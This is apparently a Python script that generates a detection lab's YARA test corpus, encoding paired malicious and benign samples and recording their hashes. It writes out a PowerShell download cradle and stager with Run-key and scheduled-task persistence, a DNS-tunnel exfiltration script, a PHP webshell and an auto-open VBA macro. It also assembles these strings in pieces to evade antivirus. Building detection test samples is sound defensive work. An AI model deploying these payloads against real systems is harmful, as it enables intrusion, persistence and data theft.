"""One-off: build the lab's YARA samples and store them XOR(0x5A)+base64 encoded.

Strings are assembled from pieces so this script itself never contains a complete
webshell / download-cradle literal that host AV might flag.
"""
import base64
import hashlib
import io
import json
import random
import struct
import sys
import zipfile
from pathlib import Path

OUT = Path(sys.argv[1])
OUT.mkdir(parents=True, exist_ok=True)
rng = random.Random(4242)
KEY = 0x5A

C2 = "sync.cloudmetrics-api" + ".test"
STAGER = "files.dropzone-share" + ".test"
UA = "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)"
NWC = "New-Object " + "Net." + "WebClient"
CRADLE = "IEX (" + NWC + ").Download" + "String('http://" + STAGER + "/a.ps1')"
ENC = base64.b64encode(CRADLE.encode("utf-16-le")).decode()


def fake_pe(strings: list[bytes], size: int, seed: int) -> bytes:
    r = random.Random(seed)
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<H", dos, 2, 0x90)
    struct.pack_into("<I", dos, 60, 0x80)
    stub = b"\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21This program cannot be run in DOS mode.\r\r\n$"
    stub = stub.ljust(0x80 - 64, b"\x00")
    coff = b"PE\x00\x00" + struct.pack("<HHIIIHH", 0x8664, 3, 0x6650A1C2, 0, 0, 0xF0, 0x0022)
    body = bytearray(r.randbytes(size))
    pos = 0x400
    for s in strings:
        body[pos:pos + len(s) + 1] = s + b"\x00"
        pos += len(s) + 1 + r.randint(4, 40)
    return bytes(dos) + stub + coff + bytes(body)


def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


cfg = f"c2={C2};uri=/api/v2/telemetry;sleep=60;jitter=10;id=WS-FIN-07".encode()
implant = fake_pe([
    b"QBCN_CFG_V2",
    C2.encode(), b"/api/v2/telemetry", b"/api/v2/upload", UA.encode(),
    b"Global\\QB-7731-mtx",
    b"cmd.exe /c %s",
    b"Software\\Classes\\ms-settings\\Shell\\Open\\command", b"DelegateExecute", b"fodhelper.exe",
    b"comsvcs.dll", b"MiniDump",
    b"\x51\x42\x43\x4e" + xor(cfg, b"qb!"),
], 12000, 1)

benign_pe = fake_pe([
    b"Microsoft Teams Meeting Add-in", b"https://teams.microsoft.com", b"Microsoft Corporation",
    b"LegalCopyright", b"(c) Microsoft Corporation. All rights reserved.",
], 9000, 2)

stager = "\r\n".join([
    "# Teams update helper",
    "$u = 'http://" + STAGER + "/dl/msteamsupd.exe'",
    "$d = \"$env:APPDATA\\Microsoft\\Teams\\update\"",
    "New-Item -ItemType Directory -Force -Path $d | Out-Null",
    "$p = Join-Path $d 'msteamsupd.exe'",
    "(" + NWC + ").Download" + "File($u, $p)",
    "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'TeamsUpdater' -Value $p",
    "schtasks.exe /create /tn \"\\Microsoft\\Windows\\OneDriveSync Health\" /tr $p /sc onlogon /rl limited /f | Out-Null",
    "Start-Process -WindowStyle Hidden -FilePath $p",
    "",
]).encode()

dnsx = "\r\n".join([
    "param([string]$f, [string]$d, [string]$s)",
    "$b = [IO.File]::ReadAllBytes($f)",
    "$b32 = 'abcdefghijklmnopqrstuvwxyz234567'",
    "function To-B32([byte[]]$x){ $bits=''; foreach($y in $x){ $bits += [Convert]::ToString($y,2).PadLeft(8,'0') };"
    " ($bits -split '(.{5})' | ?{$_} | %{ $b32[[Convert]::ToInt32($_.PadRight(5,'0'),2)] }) -join '' }",
    "for($i=0; $i -lt $b.Length; $i+=30){ $c = To-B32 $b[$i..([Math]::Min($i+29,$b.Length-1))]",
    "  Resolve-DnsName -Name \"$c.$($i/30).$d\" -Type TXT -Server $s -DnsOnly | Out-Null",
    "  Start-Sleep -Milliseconds (Get-Random -Minimum 1500 -Maximum 3800) }",
    "",
]).encode()

shell_fn = "shell" + "_exec"
req = "$_REQ" + "UEST"
webshell = ("<?php\n// image resize helper\nif(isset(" + req + "['c'])){ echo \"<pre>\" . " + shell_fn + "(" + req
            + "['c']) . \"</pre>\"; }\n?>\n").encode()
benign_php = (b"<?php\n// Meridian Freight - shipment tracking landing page\n$title = 'Track your shipment';\n"
              b"include __DIR__ . '/inc/header.php';\n$id = htmlspecialchars($_GET['id'] ?? '');\n"
              b"echo \"<h1>$title</h1><p>Shipment: $id</p>\";\ninclude __DIR__ . '/inc/footer.php';\n?>\n")
benign_ps1 = (b"# IT inventory script - runs from WS-IT-01\r\n$computers = Get-ADComputer -Filter * | Select-Object -Expand Name\r\n"
              b"foreach ($c in $computers) {\r\n  Get-CimInstance Win32_OperatingSystem -ComputerName $c |\r\n"
              b"    Select-Object CSName, Caption, LastBootUpTime | Export-Csv C:\\IT\\inventory.csv -Append -NoTypeInformation\r\n}\r\n")


def office_zip(with_macro: bool) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Adjustments" sheetId="1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", "<worksheet><sheetData><row><c><v>Employee</v></c><c><v>Adjustment</v></c></row></sheetData></worksheet>")
        if with_macro:
            vba = ("Attribute VB_Name = \"ThisWorkbook\"\r\nPrivate Sub Workbook_Open()\r\n"
                   "    Dim s As String\r\n    s = \"cmd.exe /c powershell -nop -w hidden -enc " + ENC + "\"\r\n"
                   "    Shell s, vbHide\r\nEnd Sub\r\n")
            z.writestr("xl/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 24 + vba.encode())
    return buf.getvalue()


samples = {
    "msteamsupd.exe": (implant, True, "QuillBeacon implant dropped on WS-FIN-07 (fake, non-runnable PE)"),
    "Q4_Payroll_Adjustment.xlsm": (office_zip(True), True, "Phishing attachment with auto-open macro"),
    "a.ps1": (stager, True, "Stage-2 PowerShell downloader served by files.dropzone-share.test"),
    "dnsx.ps1": (dnsx, True, "DNS-tunnel exfiltration script used on SRV-FILE-01"),
    "img.php": (webshell, True, "PHP webshell planted on WEB-01"),
    "teams_addin.exe": (benign_pe, False, "Benign fake PE (false-positive check)"),
    "Invoice_Tracker.xlsx": (office_zip(False), False, "Benign spreadsheet without macros"),
    "track.php": (benign_php, False, "Benign PHP page from WEB-01"),
    "Get-Inventory.ps1": (benign_ps1, False, "Benign IT admin script"),
}

manifest = {}
for name, (data, mal, desc) in samples.items():
    enc = base64.b64encode(bytes(b ^ KEY for b in data)).decode()
    (OUT / f"{name}.b64").write_text("\n".join(enc[i:i + 76] for i in range(0, len(enc), 76)) + "\n")
    manifest[name] = {"malicious": mal, "description": desc, "size": len(data),
                      "sha256": hashlib.sha256(data).hexdigest(), "md5": hashlib.md5(data).hexdigest()}
(OUT / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n")
(OUT / "encoded_command.txt").write_text(ENC + "\n")
print(json.dumps({k: v["sha256"][:16] for k, v in manifest.items()}, indent=1))
